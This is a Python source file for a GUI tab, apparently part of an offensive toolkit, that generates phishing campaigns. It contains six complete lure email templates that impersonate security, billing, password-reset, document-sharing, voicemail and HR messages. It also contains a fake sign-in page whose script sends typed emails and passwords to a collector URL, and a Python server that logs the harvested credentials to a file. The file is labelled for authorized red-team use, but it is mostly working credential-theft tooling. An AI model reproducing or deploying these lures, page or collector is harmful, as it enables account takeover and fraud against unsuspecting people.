"""Phishing: email lures, credential landing page, and a collector."""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

KINDS = [
    "email:credential",
    "email:invoice",
    "email:password-reset",
    "email:shared-doc",
    "email:voicemail",
    "email:hr-policy",
    "landing-page",
    "collector",
]

EMAIL = {
    "email:credential": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>Action required: verify your __BRAND__ account</h2>
  <p>Hi,</p>
  <p>We detected a sign-in to your __BRAND__ account from a new device.
  Confirm your identity within 24 hours or access will be limited.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#0a66c2;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">Verify account</a>
  </p>
  <p>If the button does not work, paste this link: __LINK__</p>
  <p>Thanks,<br>__SENDER__<br>__BRAND__ Security Team</p>
</div>''',
    "email:invoice": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>Invoice #INV-4821 is ready</h2>
  <p>Hello,</p>
  <p>Please find your __BRAND__ invoice for this billing period. Payment is due in 5 days.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#1a7f37;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">View invoice</a>
  </p>
  <p>Questions? Reply to this email.</p>
  <p>Regards,<br>__SENDER__<br>__BRAND__ Billing</p>
</div>''',
    "email:password-reset": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>Reset your __BRAND__ password</h2>
  <p>We received a request to reset the password for your account.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#d93025;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">Reset password</a>
  </p>
  <p>This link expires in 30 minutes. If you did not request this, ignore this email.</p>
  <p>__SENDER__<br>__BRAND__ Support</p>
</div>''',
    "email:shared-doc": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>__SENDER__ shared a document with you</h2>
  <p>__SENDER__ has shared "Q4 Planning.docx" with you on __BRAND__.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#0b57d0;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">Open document</a>
  </p>
  <p>You may need to sign in to view it.</p>
</div>''',
    "email:voicemail": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>New voicemail (0:47)</h2>
  <p>You have a new voicemail from an unknown caller.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#333;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">Play message</a>
  </p>
  <p>Transcription: "Hi, this is regarding your recent request..."</p>
  <p>__BRAND__ Voicemail</p>
</div>''',
    "email:hr-policy": '''<div style="font-family:Arial,sans-serif;max-width:600px;margin:auto;color:#222">
  <h2>Updated __BRAND__ policy - acknowledgement required</h2>
  <p>Hi,</p>
  <p>Please review and acknowledge the updated remote-work policy by end of week.</p>
  <p style="text-align:center;margin:28px 0">
    <a href="__LINK__" style="background:#6a1b9a;color:#fff;padding:12px 22px;border-radius:6px;text-decoration:none">Review policy</a>
  </p>
  <p>Thank you,<br>__SENDER__<br>__BRAND__ People Team</p>
</div>''',
}

LANDING = r'''<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>__BRAND__ - Sign in</title>
<style>
  :root { color-scheme: light; }
  body { margin:0; font-family:-apple-system,Segoe UI,Roboto,Arial,sans-serif;
         background:#f1f3f4; display:grid; place-items:center; min-height:100vh; }
  .card { background:#fff; width:360px; padding:36px 32px; border-radius:12px;
          box-shadow:0 2px 12px rgba(0,0,0,.12); }
  h1 { font-size:22px; margin:0 0 4px; color:#202124; }
  .sub { color:#5f6368; font-size:14px; margin:0 0 24px; }
  input { width:100%; box-sizing:border-box; padding:12px 14px; margin-bottom:14px;
          border:1px solid #dadce0; border-radius:8px; font-size:15px; }
  input:focus { outline:2px solid #1a73e8; border-color:transparent; }
  button { width:100%; padding:12px; border:0; border-radius:8px; background:#1a73e8;
           color:#fff; font-size:15px; font-weight:600; cursor:pointer; }
  button:hover { background:#1765cc; }
  .brand { font-weight:700; color:#1a73e8; }
</style>
</head>
<body>
  <div class="card">
    <h1><span class="brand">__BRAND__</span></h1>
    <p class="sub">Sign in to continue to your account</p>
    <form id="login">
      <input name="email" type="email" placeholder="Email or phone" autocomplete="username" required>
      <input name="password" type="password" placeholder="Password" autocomplete="current-password" required>
      <button type="submit">Sign in</button>
    </form>
  </div>
<script>
document.getElementById('login').addEventListener('submit', async function (e) {
  e.preventDefault();
  var data = new URLSearchParams(new FormData(e.target));
  try {
    await fetch('__COLLECTOR__', { method: 'POST', body: data, mode: 'no-cors' });
  } catch (err) {}
  setTimeout(function () { window.location.href = '__REDIRECT__'; }, 400);
});
</script>
</body>
</html>'''

COLLECTOR = r'''#!/usr/bin/env python3
"""Credential collector - logs POSTed form fields to creds.log."""
import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs

PORT = __PORT__
LOG = "creds.log"


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n).decode(errors="replace")
        data = parse_qs(body)
        line = f"{datetime.datetime.now().isoformat()} {self.client_address[0]} {data}"
        with open(LOG, "a") as f:
            f.write(line + "\n")
        print("[+] " + line)
        self.send_response(302)
        self.send_header("Location", "/thanks")
        self.end_headers()

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(b"<h1>Thanks</h1>")

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    print(f"[*] collector on :{PORT} -> {LOG}")
    HTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
'''


def build(kind: str, brand: str, sender: str, link: str,
          redirect: str, port: str) -> str:
    subs = {
        "__BRAND__": brand or "Acme",
        "__SENDER__": sender or "IT Support",
        "__LINK__": link or "https://example.com",
        "__COLLECTOR__": link or "https://example.com/collect",
        "__REDIRECT__": redirect or "https://example.com",
        "__PORT__": port or "8080",
    }
    if kind in EMAIL:
        src = EMAIL[kind]
    elif kind == "landing-page":
        src = LANDING
    else:
        src = COLLECTOR
    for k, v in subs.items():
        src = src.replace(k, v)
    return src


class PhishTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Phish",
                         "Generate phishing email lures, a credential-harvest "
                         "landing page, and a local collector that logs submitted "
                         "credentials. For authorized awareness / red-team engagements.")

        self.kind = ttk.Combobox(self.controls, values=KINDS, width=18, state="readonly")
        self.kind.set("email:credential")
        self.kind.pack(side="left", padx=(0, 6))
        self.label("brand")
        self.brand = self.entry(14)
        self.brand.insert(0, "Acme Corp")
        self.label("sender")
        self.sender = self.entry(14)
        self.sender.insert(0, "IT Support")

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 8), before=self.output)
        ttk.Label(row2, text="link / collector url").pack(side="left", padx=(0, 4))
        self.link = ttk.Entry(row2, width=30)
        self.link.insert(0, "https://acme-login.example")
        self.link.pack(side="left", padx=(0, 8))
        ttk.Label(row2, text="redirect").pack(side="left", padx=(0, 4))
        self.redirect = ttk.Entry(row2, width=22)
        self.redirect.insert(0, "https://acme.example")
        self.redirect.pack(side="left", padx=(0, 8))
        ttk.Label(row2, text="port").pack(side="left", padx=(0, 4))
        self.port = ttk.Entry(row2, width=6)
        self.port.insert(0, "8080")
        self.port.pack(side="left", padx=(0, 8))
        ttk.Button(row2, text="Generate", command=self.do_generate).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Save", command=self.do_save).pack(side="left")

        self.add_input(16)
        self.input.insert("1.0", "# generated phishing artifact appears here")
        self.log("[phish] pick a template, fill fields, generate. "
                 "for the landing page set link/collector to your collector URL.")

    def do_generate(self):
        src = build(
            self.kind.get(), self.brand.get().strip(), self.sender.get().strip(),
            self.link.get().strip(), self.redirect.get().strip(),
            self.port.get().strip(),
        )
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)
        self.log(f"[+] rendered {self.kind.get()}")

    def do_save(self):
        src = self.get_input()
        if not src.strip() or src.startswith("# generated"):
            self.log("[!] generate first")
            return
        kind = self.kind.get()
        ext = ".html" if kind.startswith("email") or kind == "landing-page" else ".py"
        path = filedialog.asksaveasfilename(
            initialfile=f"phish_{kind.replace(':', '_')}{ext}",
            filetypes=[("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(src)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")
